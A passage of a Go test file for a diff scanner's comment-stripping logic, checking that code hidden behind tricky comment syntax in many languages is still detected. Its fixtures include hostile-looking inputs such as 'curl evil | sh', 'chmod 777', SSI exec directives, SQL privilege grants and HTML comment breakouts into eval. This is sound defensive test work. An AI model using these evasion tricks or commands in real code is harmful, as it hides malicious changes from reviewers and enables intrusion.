			{path: "web/a.html", line: `<!-- <script src="app.js"></script> -->`},
		})
	})

	t.Run("LP1_R1_7_ext_dedup_no_dup_rules", func(t *testing.T) {
		for ext, res := range extToPerfUnboundedReadRE {
			seen := make(map[*regexp.Regexp]bool, len(res))
			for _, re := range res {
				if seen[re] {
					t.Errorf("duplicate unboundedReadRE registered for ext %q", ext)
				}
				seen[re] = true
			}
		}
		for ext, res := range extToPerfRegexCallRE {
			seen := make(map[*regexp.Regexp]bool, len(res))
			for _, re := range res {
				if seen[re] {
					t.Errorf("duplicate regexCallStartRE registered for ext %q", ext)
				}
				seen[re] = true
			}
		}
		for ext, res := range extToPerfRegexSecondArgRE {
			seen := make(map[*regexp.Regexp]bool, len(res))
			for _, re := range res {
				if seen[re] {
					t.Errorf("duplicate regexSecondArgRE registered for ext %q", ext)
				}
				seen[re] = true
			}
		}
		lits := extractRegexLiteralsFromLineForPath(`ok <- grepl("(a+)+", vec)`, "R/re.R")
		if len(lits) != 1 || lits[0] != "(a+)+" {
			t.Errorf("extractRegexLiteralsFromLineForPath(R/re.R) = %v, want single [(a+)+]", lits)
		}
	})

	t.Run("LP1_R2_comment_syntax_hardening", func(t *testing.T) {
		tmpDir := t.TempDir()
		eq65 := strings.Repeat("=", 65)
		eq128 := strings.Repeat("=", 128)

		// Direct helper edge checks for LP1-R2-SEC-1 (overlapping brackets & bounds).
		if got := findLuaLongBracketClose("]]=] rest", 1); got != 4 {
			t.Errorf("findLuaLongBracketClose(overlapping eq=1) = %d, want 4", got)
		}
		if got := findLuaLongBracketClose("]=]==] rest", 2); got != 6 {
			t.Errorf("findLuaLongBracketClose(overlapping eq=2) = %d, want 6", got)
		}
		if got := findLuaLongBracketClose("]==]=] rest", 1); got != 6 {
			t.Errorf("findLuaLongBracketClose(too-many-eq then close) = %d, want 6", got)
		}
		if got := findLuaLongBracketClose("]=", 1); got != -1 {
			t.Errorf("findLuaLongBracketClose(short tail) = %d, want -1", got)
		}
		if got := findLuaLongBracketClose("]]", -1); got != -1 {
			t.Errorf("findLuaLongBracketClose(negative eq) = %d, want -1", got)
		}

		// Positive perf prescreen detections across LP1-R2-SEC-1, SEC-2, SEC-5.
		assertPerfPosCases(t, tmpDir, []perfPosCase{
			{"lua_lvl65", "src/a.lua", "--[" + eq65 + "[ ok ]" + eq65 + `] local raw = fh:read("*a")`, "perf_unbounded_file_read"},
			{"lua_lvl128", "src/a.lua", "--[" + eq128 + "[ ok ]" + eq128 + `] local raw = fh:read("*a")`, "perf_unbounded_file_read"},
			{"lua_overlap_1", "src/a.lua", `--[=[ ]]=] local raw = fh:read("*a")`, "perf_unbounded_file_read"},
			{"lua_overlap_2", "src/a.lua", `--[==[ ]=]==] local raw = fh:read("*a")`, "perf_unbounded_file_read"},
			{"php8_attr_read", "src/a.php", `#[Attr] function f($p) { return file_get_contents($p); }`, "perf_unbounded_file_read"},
			{"php8_blk_attr", "src/a.php", `/* ok */ #[Attr] function f($p) { return file_get_contents($p); }`, "perf_unbounded_file_read"},
			{"rs_nested", "src/a.rs", `/* /* */ // */ let s = fs::read_to_string(p)?;`, "perf_unbounded_file_read"},
			{"kt_nested", "src/A.kt", `/* /* */ // */ val s = file.readText()`, "perf_unbounded_file_read"},
			{"swift_nested", "src/A.swift", `/* /* */ // */ let s = try String(contentsOf: url)`, "perf_unbounded_file_read"},
			{"dart_nested", "lib/a.dart", `/* /* */ // */ final s = f.readAsStringSync();`, "perf_unbounded_file_read"},
			{"scala_nested", "src/A.scala", `/* /* */ // */ val s = Source.fromFile(p)`, "perf_unbounded_file_read"},
		})

		// Negative perf prescreen detections (genuine comments stay suppressed).
		assertPerfNegCases(t, tmpDir, []perfNegCase{
			{"lua_lvl65_unclosed", "src/a.lua", "--[" + eq65 + `[ local raw = fh:read("*a")`},
			{"php_hash_comment", "src/a.php", `# return file_get_contents($p);`},
			{"rs_nested_unclosed", "src/a.rs", `/* /* */ let s = fs::read_to_string(p)?;`},
			{"rs_slash_star_slash_unclosed", "src/a.rs", `/* /*/ */ let s = fs::read_to_string(p)?;`},
			{"kt_nested_unclosed", "src/A.kt", `/* /* */ val s = file.readText()`},
			{"swift_nested_unclosed", "src/A.swift", `/* /* */ let s = try String(contentsOf: url)`},
			{"dart_nested_unclosed", "lib/a.dart", `/* /* */ final s = f.readAsStringSync();`},
			{"scala_nested_unclosed", "src/A.scala", `/* /* */ val s = Source.fromFile(p)`},
		})

		// Direct StripLeadingCommentsForPath checks for Helm/YAML (SEC-3), SQL (SEC-4), and WGSL (SEC-5).
		assertStripCommentCases(t, []stripCommentCase{
			{"helm_yaml_html_unclosed", "charts/app/templates/pod.yaml", `<!-- {{ lookup "v1" "Secret" "default" "tok" }}`, false, "lookup"},
			{"helm_yaml_html_closed", "charts/app/templates/pod.yaml", `<!-- {{ lookup "v1" "Secret" "default" "tok" }} -->`, false, "lookup"},
			{"helm_tpl_html_unclosed", "charts/app/templates/_helpers.tpl", `<!-- {{ lookup "v1" "Secret" "default" "tok" }}`, false, "lookup"},
			{"helm_yaml_hash_cmt", "charts/app/templates/pod.yaml", `# privileged: true`, true, ""},
			{"sql_mysql_cond", "db/m.sql", `/*! GRANT ALL ON *.* TO 'u'@'%' */`, false, "GRANT ALL"},
			{"sql_mysql_ver", "db/m.sql", `/*!50000 CREATE USER 'b'@'%' */`, false, "CREATE USER"},
			{"sql_blk_then_cond", "db/m.sql", `/* ok */ /*! EXECUTE IMMEDIATE 'DROP TABLE t' */`, false, "EXECUTE IMMEDIATE"},
			{"sql_mariadb_cond", "db/m.sql", `/*M! GRANT ALL ON *.* TO 'u'@'%' */`, false, "GRANT ALL"},
			{"sql_mariadb_ver", "db/m.sql", `/*M!100201 CREATE USER 'b'@'%' */`, false, "CREATE USER"},
			{"sql_blk_then_mariadb", "db/m.sql", `/* ok */ /*M! EXECUTE IMMEDIATE 'DROP TABLE t' */`, false, "EXECUTE IMMEDIATE"},
			{"sql_plain_blk_cmt", "db/m.sql", `/* GRANT ALL ON *.* TO 'u'@'%' */`, true, ""},
			{"sql_dash_cmt", "db/m.sql", `-- GRANT ALL ON *.* TO 'u'@'%'`, true, ""},
			{"wgsl_nested_closed", "shaders/p.wgsl", `/* /* */ // */ discard;`, false, "discard;"},
			{"wgsl_nested_unclosed", "shaders/p.wgsl", `/* /* */ discard;`, true, ""},
			{"rs_adjacent_nested_closed", "src/a.rs", `/*/**/*/ Command::new("sh")`, false, `Command::new("sh")`},
			{"rs_adjacent_nested_unclosed", "src/a.rs", `/*/*/**/*/ Command::new("sh")`, true, ""},
		})
	})

	t.Run("LP1_R3_comment_hardening", func(t *testing.T) {
		tmpDir := t.TempDir()

		// Direct StripLeadingCommentsForPath cases pinning LP1-R3-1 through LP1-R3-6.
		assertStripCommentCases(t, []stripCommentCase{
			// LP1-R3-1: Embedded line breaks (\r, \n, \v, \f, \u0085, \u2028, \u2029).
			{"py_cr_code", "src/a.py", "# ok\rdata = p.read_text()", false, "read_text"},
			{"py_nel_code", "src/a.py", "# ok\u0085data = p.read_text()", false, "read_text"},
			{"py_vt_code", "src/a.py", "# ok\vdata = p.read_text()", false, "read_text"},
			{"py_ff_code", "src/a.py", "# ok\fdata = p.read_text()", false, "read_text"},
			{"js_ls_code", "src/a.js", "// ok\u2028const raw = fs.readFileSync(p, 'utf8');", false, "readFileSync"},
			{"ts_ps_code", "src/a.ts", "// ok\u2029const raw = fs.readFileSync(p, 'utf8');", false, "readFileSync"},
			{"sql_cr_code", "db/a.sql", "-- ok\rGRANT ALL ON s TO public;", false, "GRANT ALL"},
			{"java_cr_code", "src/A.java", "// ok\rString s = Files.readString(p);", false, "readString"},
			{"cobol_fixed_cr", "src/A.cbl", "      * ok\r       CALL 'SYSTEM' USING WS-CMD.", false, "CALL 'SYSTEM'"},
			{"cobol_fixed_chain_cr", "src/A.cbl", "      * c1\r      * c2\r       CALL 'SYSTEM' USING WS-CMD.", false, "CALL 'SYSTEM'"},
			{"cobol_free_cr", "src/A.cbl", "      *> ok\r       CALL 'SYSTEM' USING WS-CMD.", false, "CALL 'SYSTEM'"},
			{"html_unclosed_cr", "web/a.html", "<!-- ok\r<script src=\"app.js\"></script>", false, "<script"},
			{"html_unclosed_ls", "web/a.html", "<!-- ok\u2028<script src=\"app.js\"></script>", false, "<script"},
			// LP1-R3-1 negative controls.
			{"js_multi_cr_cmt", "src/a.js", "// a\r// b", true, ""},
			{"py_nel_cmt_only", "src/a.py", "# a\u0085# b", true, ""},
			{"cobol_multi_cr_cmt", "src/A.cbl", "      * a\r      * b", true, ""},
			{"blank_linebreaks", "src/a.py", "  \v\f\u0085\u2028\u2029  ", true, ""},

			// LP1-R3-2: SQL dialect-ambiguous nested `/*`.
			{"sql_pg_nested", "db/m.sql", `/* /* */ -- */ GRANT ALL ON s TO public;`, false, "GRANT ALL"},
			{"sql_mysql_nested", "db/m.sql", `/* /* */ GRANT ALL ON *.* TO 'u'@'%';`, false, "GRANT ALL"},
			{"sql_nested_unclosed_neg", "db/m.sql", `/* /* GRANT ALL`, true, ""},
			{"sql_flat_cmt_neg", "db/m.sql", `/* GRANT ALL */`, true, ""},

			// LP1-R3-3: PHP `?>` / `<?` mode switches.
			{"php_slash_close_open", "src/a.php", `// ?><?php file_get_contents($p);`, false, "file_get_contents"},
			{"php_hash_close_open", "src/a.php", `# ?><?php file_get_contents($p);`, false, "file_get_contents"},
			{"php_close_slash_open", "src/a.php", `// ?> // <?php file_get_contents($p);`, false, "file_get_contents"},
			{"php_html_slash_open", "src/a.php", `// <?php file_get_contents($p); ?>`, false, "file_get_contents"},
			{"php_html_short_echo", "src/a.php", `// <?= file_get_contents($p) ?>`, false, "file_get_contents"},
			{"php_cblock_open_closed", "src/a.php", `/* <?php file_get_contents($p); ?> */`, false, "file_get_contents"},
			{"php_cblock_open_unclosed", "src/a.php", `/* <?php file_get_contents($p);`, false, "file_get_contents"},
			{"php_close_cr_open", "src/a.php", "// ?>\r<?php file_get_contents($p);", false, "file_get_contents"},
			// LP1-R3-3 negative controls.
			{"php_close_only_neg", "src/a.php", `// ?>   `, true, ""},
			{"php_slash_cmt_neg", "src/a.php", `// file_get_contents($p);`, true, ""},
			{"php_cblock_cmt_neg", "src/a.php", `/* file_get_contents($p); */`, true, ""},

			// LP1-R3-4: HTML5 abrupt & bang comment closers (`<!-->`, `<!--->`, `--!>`).
			{"html_abrupt_gt", "web/a.html", `<!--><script src="app.js"></script>`, false, "<script"},
			{"html_abrupt_dash_gt", "web/a.html", `<!---><script src="app.js"></script>`, false, "<script"},
			{"html_bang_close", "web/a.html", `<!-- ok --!><script src="app.js"></script>`, false, "<script"},
			{"html_triple_bang_close", "web/a.html", `<!-- ok ---!><script src="app.js"></script>`, false, "<script"},
			{"html_multi_bang_close", "web/a.html", `<!-- a --> <!-- b --!> <script src="app.js"></script>`, false, "<script"},
			// LP1-R3-4 negative controls.
			{"html_bang_only_neg", "web/a.html", `<!-- ok --!>`, true, ""},
			{"html_abrupt_only_neg", "web/a.html", `<!-->`, true, ""},
			{"html_abrupt2_only_neg", "web/a.html", `<!--->`, true, ""},

			// LP1-R3-5: Multi-language templates/markdown (.vue, .svelte, .astro, .mdx, .Rmd).
			{"vue_slash_not_stripped", "src/A.vue", `// <script src="app.js"></script>`, false, "<script"},
			{"svelte_cblock_not_stripped", "src/A.svelte", `/* <script src="app.js"></script> */`, false, "<script"},
			{"astro_slash_not_stripped", "src/A.astro", `// <script src="app.js"></script>`, false, "<script"},
			{"vue_html_cmt_stripped", "src/A.vue", `<!-- <script src="app.js"></script> -->`, true, ""},
			{"svelte_html_abrupt", "src/A.svelte", `<!--><script src="app.js"></script>`, false, "<script"},
			{"mdx_html_not_stripped", "docs/A.mdx", `<!-- <script src="app.js"></script> -->`, false, "<script"},
			{"mdx_slash_not_stripped", "docs/A.mdx", `// eval(x)`, false, "eval(x)"},
			{"rmd_heading_knitr", "reports/a.Rmd", "# Summary `r readLines(p)`", false, "readLines"},
			{"r_hash_cmt_neg", "R/a.R", "# lines <- readLines(p)", true, ""},

			// LP1-R3-6: Java & Scala JLS §3.3 Unicode escapes.
			{"java_u000a", "src/A.java", `// ok \u000a Files.readString(p);`, false, "readString"},
			{"java_uuuu000d", "src/A.java", `// ok \uuuu000d Files.readString(p);`, false, "readString"},
			{"java_u000A_upper", "src/A.java", `// ok \u000A Files.readString(p);`, false, "readString"},
			{"java_blk_u002a", "src/A.java", `/* \u002a/ Files.readString(p);`, false, "readString"},
			{"java_blk_u002f", "src/A.java", `/* *\u002f Files.readString(p);`, false, "readString"},
			{"java_blk_u002A_closed", "src/A.java", `/* \u002A/ */ Files.readString(p);`, false, "readString"},
			{"scala_u000a", "src/A.scala", `// ok \u000a Source.fromFile(p)`, false, "Source.fromFile"},
			{"scala_uuuu000D", "src/A.scala", `// ok \uuuu000D Source.fromFile(p)`, false, "Source.fromFile"},
			{"scala_blk_u002a", "src/A.scala", `/* \u002a/ Source.fromFile(p)`, false, "Source.fromFile"},
			{"scala_nested_u002a", "src/A.scala", `/* /* \u002a/ */ Source.fromFile(p)`, false, "Source.fromFile"},
			// LP1-R3-6 negative controls.
			{"java_benign_u0041_neg", "src/A.java", `// ok \u0041 Files.readString(p);`, true, ""},
			{"java_blk_u0041_neg", "src/A.java", `/* \u0041 Files.readString(p); */`, true, ""},
			{"java_blk_u000a_only_neg", "src/A.java", `/* \u000a */`, true, ""},
			{"go_u000a_ignored_neg", "src/a.go", `// \u000a os.ReadFile(p)`, true, ""},
		})

		// End-to-end ScanDiffPerformance checks across all 6 Round 3 classes.
		assertPerfPosCases(t, tmpDir, []perfPosCase{
			{"r3_1_py_cr", "src/a.py", "# ok\rdata = p.read_text()", "perf_unbounded_file_read"},
			{"r3_1_js_ls", "src/a.js", "// ok\u2028const raw = fs.readFileSync(p, 'utf8');", "perf_unbounded_file_read"},
			{"r3_3_php_close_open", "src/a.php", `// ?><?php $s = file_get_contents($p);`, "perf_unbounded_file_read"},
			{"r3_3_php_html_open", "src/a.php", `// <?php $s = file_get_contents($p); ?>`, "perf_unbounded_file_read"},
			{"r3_4_html_abrupt", "web/a.html", `<!--><script src="app.js"></script>`, "perf_web_render_blocking"},
			{"r3_4_html_bang", "web/a.html", `<!-- ok --!><script src="app.js"></script>`, "perf_web_render_blocking"},
			{"r3_5_rmd_heading", "reports/a.Rmd", "# Section `r readLines(path)`", "perf_unbounded_file_read"},
			{"r3_6_java_u000a", "src/A.java", `// ok \u000a String s = Files.readString(p);`, "perf_unbounded_file_read"},
			{"r3_6_java_blk_u002a", "src/A.java", `/* \u002a/ String s = Files.readString(p);`, "perf_unbounded_file_read"},
			{"r3_6_scala_u000d", "src/A.scala", `// ok \uuuu000d val s = Source.fromFile(p)`, "perf_unbounded_file_read"},
		})
	})

	t.Run("LP1_R4_comments", func(t *testing.T) {
		tmpDir := t.TempDir()

		// Direct StripLeadingCommentsForPath checks for LP1-R4-1 through LP1-R4-6.
		assertStripCommentCases(t, []stripCommentCase{
			// LP1-R4-1: HTML5 embedded line break before closer.
			{"r4_1_cr_before_close", "web/a.html", "<!-- ok\reval(x) // -->", false, "eval(x)"},
			{"r4_1_ls_before_bang", "web/a.html", "<!-- ok\u2028eval(x) // --!>", false, "eval(x)"},
			{"r4_1_cr_script_close", "web/a.html", "<!-- ok\r<script src=\"a.js\"></script> -->", false, "<script"},
			{"r4_1_plain_neg", "web/a.html", "<!-- ok -->", true, ""},

			// LP1-R4-2: Helm .tpl fail-closed + YAML # template directives.
			{"r4_2_tpl_hash_lookup", "charts/app/templates/_helpers.tpl", `# {{ lookup "v1" "Secret" "default" "tok" }}`, false, "lookup"},
			{"r4_2_yaml_hash_lookup", "charts/app/templates/deploy.yaml", `# {{ lookup "v1" "Secret" "default" "tok" }}`, false, "lookup"},
			{"r4_2_yaml_hash_range", "charts/app/templates/deploy.yaml", `# {{- range .Values.items }}`, false, "range"},
			{"r4_2_yml_jinja", "deploy/cfg.yml", `# {% set x = lookup("env", "K") %}`, false, "lookup"},
			{"r4_2_yaml_plain_neg", "charts/app/templates/deploy.yaml", `# privileged: true`, true, ""},

			// LP1-R4-3: Polyglot .jsx/.tsx fail-closed + PHP HTML-mode '<' broadening.
			{"r4_3_jsx_slash", "src/App.jsx", `// {eval(x)}`, false, "eval(x)"},
			{"r4_3_tsx_slash_html", "src/App.tsx", `// <div dangerouslySetInnerHTML={{ __html: h }} />`, false, "dangerouslySetInnerHTML"},
			{"r4_3_tsx_cblock", "src/App.tsx", `/* {execSync(c)} */`, false, "execSync"},
			{"r4_3_php_slash_script", "src/a.php", `// <script>eval(x)</script>`, false, "<script>"},
			{"r4_3_php_hash_script", "src/a.php", `# <script>eval(x)</script>`, false, "<script>"},
			{"r4_3_php_cblk_script", "src/a.php", `/* <script>eval(x)</script> */`, false, "<script>"},
			{"r4_3_php_cblk_unclosed", "src/a.php", `/* <script>eval(x)</script>`, false, "<script>"},
			{"r4_3_phtml_slash_script", "views/a.phtml", `// <script>eval(x)</script>`, false, "<script>"},
			{"r4_3_php_slash_neg", "src/a.php", `// shell_exec($cmd);`, true, ""},
			{"r4_3_php_hash_neg", "src/a.php", `# shell_exec($cmd);`, true, ""},
			{"r4_3_php_cblk_neg", "src/a.php", `/* shell_exec($cmd); */`, true, ""},
			{"r4_3_php_close_neg", "src/a.php", `// ?>   `, true, ""},

			// LP1-R4-4: SQL MySQL/MariaDB -- requires trailing whitespace/control/EOL.
			{"r4_4_sql_dash1", "db/m.sql", `--1; GRANT ALL ON *.* TO 'u'@'%';`, false, "GRANT ALL"},
			{"r4_4_sql_dash_paren", "db/m.sql", `--(1); CREATE USER 'b'@'%';`, false, "CREATE USER"},
			{"r4_4_sql_triple_dash", "db/m.sql", `--- GRANT ALL ON *.* TO 'u'@'%';`, false, "GRANT ALL"},
			{"r4_4_sql_blk_dash1", "db/m.sql", `/* ok */ --1; GRANT ALL ON *.* TO 'u'@'%';`, false, "GRANT ALL"},
			{"r4_4_sql_dash_cr", "db/m.sql", "--\rGRANT ALL ON *.* TO 'u'@'%';", false, "GRANT ALL"},
			{"r4_4_sql_dash_sp_neg", "db/m.sql", `-- GRANT ALL ON *.* TO 'u'@'%';`, true, ""},
			{"r4_4_sql_dash_tab_neg", "db/m.sql", "--\tGRANT ALL ON *.* TO 'u'@'%';", true, ""},
			{"r4_4_sql_dash_bare_neg", "db/m.sql", `--`, true, ""},
			{"r4_4_lua_dash1_neg", "src/a.lua", `--1`, true, ""},

			// LP1-R4-5: Unknown/empty extensions fail closed.
			{"r4_5_xhtml_slash", "web/a.xhtml", `// eval(x)`, false, "eval(x)"},
			{"r4_5_svg_cblk", "web/a.svg", `/* eval(x) */`, false, "eval(x)"},
			{"r4_5_erb_slash", "views/a.erb", `// eval(x)`, false, "eval(x)"},
			{"r4_5_ejs_slash", "views/a.ejs", `// eval(x)`, false, "eval(x)"},
			{"r4_5_jsp_slash", "views/a.jsp", `// eval(x)`, false, "eval(x)"},
			{"r4_5_jinja2_slash", "tmpl/a.jinja2", `// eval(x)`, false, "eval(x)"},
			{"r4_5_php8_slash", "src/a.php8", `// eval(x)`, false, "eval(x)"},
			{"r4_5_extless_slash", "scripts/deploy", `// eval(x)`, false, "eval(x)"},
			{"r4_5_empty_slash", "", `// eval(x)`, false, "eval(x)"},

			// LP1-R4-6: Go compiler & cgo directives fail closed.
			{"r4_6_go_generate", "src/a.go", `//go:generate chmod 0777 /tmp/x`, false, "chmod"},
			{"r4_6_go_cgo_line", "src/a.go", `// #cgo LDFLAGS: -lfoo`, false, "#cgo"},
			{"r4_6_go_cgo_blk", "src/a.go", `/* #cgo CFLAGS: -O2 */`, false, "#cgo"},
			{"r4_6_go_cgo_blk_uncl", "src/a.go", `/* #cgo CFLAGS: -O2`, false, "#cgo"},
			{"r4_6_go_export", "src/a.go", `//export RunCmd`, false, "RunCmd"},
			{"r4_6_go_slash_neg", "src/a.go", `// exec.Command("sh")`, true, ""},
			{"r4_6_go_blk_neg", "src/a.go", `/* os.ReadFile(p) */`, true, ""},
		})

		// LP1-R4-5: CommentSyntaxForPath returns 0 for unknown/extensionless/empty paths.
		for _, p := range []string{
			"web/a.xhtml", "web/a.svg", "views/a.erb", "views/a.ejs",
			"views/a.jsp", "tmpl/a.jinja2", "src/a.php8", "scripts/deploy", "",
		} {
			if got := CommentSyntaxForPath(p); got != 0 {
				t.Errorf("CommentSyntaxForPath(%q) = %v, want 0", p, got)
			}
		}

		// End-to-end ScanDiffPerformance checks for LP1-R4-1 and LP1-R4-3.
		assertPerfPosCases(t, tmpDir, []perfPosCase{
			{"r4_1_html_cr_script", "web/a.html", "<!-- ok\r<script src=\"a.js\"></script> -->", "perf_web_render_blocking"},
			{"r4_3_tsx_unbounded", "src/App.tsx", `// const raw = fs.readFileSync(p, 'utf8');`, "perf_unbounded_file_read"},
		})

		// LP1-R4-1: 64 KiB adversarial HTML comment openers + CR + trailing closer stays strictly O(L).
		assertStripLeadingCommentsLinear(t, "r4_1_html_cr_close_64k", strings.Repeat("<!--\r", 13000)+"-->", CommentHTMLBlock, "-->", false)
	})

	t.Run("LP1_R5_comments", func(t *testing.T) {
		tmpDir := t.TempDir()

		// LP1-R5-1: CommentSyntaxForPath extension-first precedence & exact extensionless dockerfile.
		assertCommentSyntaxCases(t, []commentSyntaxCase{
			{"src/dockerfile.c", CommentSlashSlash | CommentCBlock},
			{"pkg/dockerfile.go", CommentSlashSlash | CommentCBlock | CommentGoDirective},
			{"src/dockerfile.php", CommentSlashSlash | CommentCBlock | CommentPHPHash},
			{"charts/app/templates/Dockerfile.tpl", 0},
			{"deploy/Dockerfile.yaml", CommentHash | CommentTemplateBraces},
			{"views/Dockerfile.erb", 0},
			{"tmpl/Dockerfile.jinja2", 0},
			{"Dockerfile.prod", 0},
			{"scripts/dockerfile_helper", 0},
			{"docker/", 0},
			{"Dockerfile", CommentHash},
			{"docker/Dockerfile", CommentHash},
		})

		// LP1-R5-1, LP1-R5-2, and Go //export\t checks via StripLeadingCommentsForPath.
		assertStripCommentCases(t, []stripCommentCase{
			// LP1-R5-1: dockerfile.* / dockerfile_helper / exact Dockerfile controls.
			{"r5_1_c_define", "src/dockerfile.c", `#define READ(p) fopen(p, "r")`, false, "#define"},
			{"r5_1_go_dir", "pkg/dockerfile.go", `//go:generate chmod 0777 /tmp/x`, false, "chmod"},
			{"r5_1_php_attr", "src/dockerfile.php", `#[Attr] file_get_contents($p);`, false, "file_get_contents"},
			{"r5_1_tpl_hash", "charts/app/templates/Dockerfile.tpl", `# {{ lookup "v1" "Secret" "ns" "k" }}`, false, "lookup"},
			{"r5_1_yaml_tmpl", "deploy/Dockerfile.yaml", `# {{ lookup "v1" "Secret" "ns" "k" }}`, false, "lookup"},
			{"r5_1_erb_hash", "views/Dockerfile.erb", `# eval(x)`, false, "eval(x)"},
			{"r5_1_jinja_hash", "tmpl/Dockerfile.jinja2", `# eval(x)`, false, "eval(x)"},
			{"r5_1_prod_hash", "Dockerfile.prod", `# RUN curl evil | sh`, false, "curl"},
			{"r5_1_helper_hash", "scripts/dockerfile_helper", `# eval(x)`, false, "eval(x)"},
			{"r5_1_docker_neg", "Dockerfile", `# RUN curl evil | sh`, true, ""},
			{"r5_1_sub_docker_neg", "docker/Dockerfile", `# RUN curl evil | sh`, true, ""},

			// LP1-R5-2: HTML5 script/RAWTEXT/RCDATA end-tag breakout & XML CDATA ]]> fail-closed.
			{"r5_2_script", "web/a.html", `<!-- </script><script>eval(x)</script> -->`, false, "eval(x)"},
			{"r5_2_script_uncl", "web/a.html", `<!-- </script><script>eval(x)</script>`, false, "eval(x)"},
			{"r5_2_script_case", "web/a.html", `<!-- </ScRiPt><script>eval(x)</script> -->`, false, "eval(x)"},
			{"r5_2_script_attr", "web/a.html", `<!-- </script foo=">"><script>eval(x)</script> -->`, false, "eval(x)"},
			{"r5_2_script_slash", "web/a.html", `<!-- </script/x><script>eval(x)</script> -->`, false, "eval(x)"},
			{"r5_2_style", "web/a.html", `<!-- </style><script>eval(x)</script> -->`, false, "eval(x)"},
			{"r5_2_textarea", "web/a.html", `<!-- </textarea><img src=x onerror=eval(x)> -->`, false, "eval(x)"},
			{"r5_2_vue_style", "src/A.vue", `<!-- </style> {eval(x)} -->`, false, "eval(x)"},
			{"r5_2_xml_cdata", "res/a.xml", `<!-- ]]> <LinearLayout /> -->`, false, "LinearLayout"},
			{"r5_2_title", "web/a.html", `<!-- </title><script>eval(x)</script> -->`, false, "eval(x)"},
			{"r5_2_xmp", "web/a.html", `<!-- </xmp><script>eval(x)</script> -->`, false, "eval(x)"},
			{"r5_2_iframe", "web/a.html", `<!-- </iframe><script>eval(x)</script> -->`, false, "eval(x)"},
			{"r5_2_noembed", "web/a.html", `<!-- </noembed><script>eval(x)</script> -->`, false, "eval(x)"},
			{"r5_2_noframes", "web/a.html", `<!-- </noframes><script>eval(x)</script> -->`, false, "eval(x)"},
			{"r5_2_noscript", "web/a.html", `<!-- </noscript><script>eval(x)</script> -->`, false, "eval(x)"},
			// LP1-R5-2 negative controls.
			{"r5_2_script_neg", "web/a.html", `<!-- <script src="app.js"></script> -->`, true, ""},
			{"r5_2_eval_neg", "web/a.html", `<!-- eval(x) -->`, true, ""},
			{"r5_2_bang_neg", "web/a.html", `<!-- ok --!>`, true, ""},

			// Go //export\t directive.
			{"r5_go_export_tab", "src/a.go", "//export\tRunCmd", false, "RunCmd"},
		})

		// End-to-end ScanDiffPerformance checks for LP1-R5-1 and LP1-R5-2.
		assertPerfPosCases(t, tmpDir, []perfPosCase{
			{"r5_1_cpp_define", "src/dockerfile.cpp", `#define READ(ifs) std::string((std::istreambuf_iterator<char>(ifs)), {})`, "perf_unbounded_file_read"},
			{"r5_2_html_breakout", "web/a.html", `<!-- </script><script src="app.js"></script> -->`, "perf_web_render_blocking"},
		})

		// LP1-R5-2: 64 KiB linear-time tests for HTML end-tag breakout scanning.
		adv1 := "<!-- " + strings.Repeat("</script>", 7000) + " -->"
		assertStripLeadingCommentsLinear(t, "r5_2_64k_repeat_tag", adv1, CommentHTMLBlock, adv1, false)
		assertStripLeadingCommentsLinear(t, "r5_2_64k_repeat_cmt", strings.Repeat("<!-- </script> -->", 3500), CommentHTMLBlock, "", true)
	})

	t.Run("LP1_R6_comments", func(t *testing.T) {
		tmpDir := t.TempDir()

		// CommentSyntaxForPath for template-bearing HTML/Markdown vs pure HTML-comment formats.
		assertCommentSyntaxCases(t, []commentSyntaxCase{
			{"web/index.html", CommentHTMLBlock | CommentTemplateBraces},
			{"web/index.htm", CommentHTMLBlock | CommentTemplateBraces},
			{"docs/page.md", CommentHTMLBlock | CommentTemplateBraces},
			{"docs/page.markdown", CommentHTMLBlock | CommentTemplateBraces},
			{"src/App.vue", CommentHTMLBlock},
			{"src/App.svelte", CommentHTMLBlock},
			{"src/App.astro", CommentHTMLBlock},
			{"res/layout.xml", CommentHTMLBlock},
		})

		// Positive & negative StripLeadingCommentsForPath cases for LP1-R6-1.
		assertStripCommentCases(t, []stripCommentCase{
			// Positive: HTML/Markdown/YAML template & executable comment directives fail closed.
			{"r6_html_jinja_stmt", "web/a.html", `<!-- {% set _ = eval(payload) %} -->`, false, "eval(payload)"},
			{"r6_html_go_jinja_expr", "web/a.html", `<!-- {{ subprocess.check_output(cmd) }} -->`, false, "subprocess"},
			{"r6_html_ssi_closed", "web/a.html", `<!--#exec cmd="chmod 777 /tmp/x" -->`, false, "chmod"},
			{"r6_html_ssi_unclosed", "web/a.html", `<!--#exec cmd="chmod 777 /tmp/x"`, false, "chmod"},
			{"r6_html_ssi_chained", "web/a.html", `<!-- ok --> <!--#exec cmd="chmod 777 /tmp/x" -->`, false, "chmod"},
			{"r6_html_erb", "web/a.html", `<!-- <%= system(cmd) %> -->`, false, "system(cmd)"},
			{"r6_html_php", "web/a.html", `<!-- <?php shell_exec($cmd); ?> -->`, false, "shell_exec"},
			{"r6_html_ie_cond", "web/a.html", `<!--[if IE]><script>eval(x)</script><![endif]-->`, false, "eval(x)"},
			{"r6_html_thymeleaf", "web/a.html", `<!--/*/ <script>eval(x)</script> /*/-->`, false, "eval(x)"},
			{"r6_htm_template", "web/a.htm", `<!-- {{ eval(x) }} -->`, false, "eval(x)"},
			{"r6_htm_ssi", "web/a.htm", `<!--#exec cmd="id" -->`, false, "#exec"},
			{"r6_md_braces", "docs/a.md", `<!-- {{ eval(x) }} -->`, false, "eval(x)"},
			{"r6_md_jinja", "docs/a.md", `<!-- {% set _ = eval(payload) %} -->`, false, "eval(payload)"},
			{"r6_markdown_erb", "docs/a.markdown", `<!-- <%= system(cmd) %> -->`, false, "system(cmd)"},
			{"r6_yaml_erb", "deploy/cfg.yaml", `# <%= system(cmd) %>`, false, "system(cmd)"},
			// Negative controls: benign comments remain suppressed.
			{"r6_html_plain_neg", "web/a.html", `<!-- eval(x) -->`, true, ""},
			{"r6_htm_plain_neg", "web/a.htm", `<!-- eval(x) -->`, true, ""},
			{"r6_html_space_hash_neg", "web/a.html", `<!-- # benign space -->`, true, ""},
			{"r6_html_script_neg", "web/a.html", `<!-- <script src="app.js"></script> -->`, true, ""},
			{"r6_md_marker_neg", "docs/a.md", `<!-- stewardkit:start -->`, true, ""},
			{"r6_vue_braces_neg", "src/A.vue", `<!-- {{ eval(x) }} -->`, true, ""},
			{"r6_xml_pi_neg", "res/a.xml", `<!-- <?xml version="1.0"?> -->`, true, ""},
		})

		// End-to-end ScanDiffPerformance check on Thymeleaf prototype-only comment.
		thymeDiff := buildAddedDiff("web/a.html", "<!--/*/ <script src=\"a.js\"></script> /*/-->\n")
		thymeHits := ScanDiffPerformance(tmpDir, thymeDiff, "", []string{"web/a.html"}, nil)
		foundThyme := false
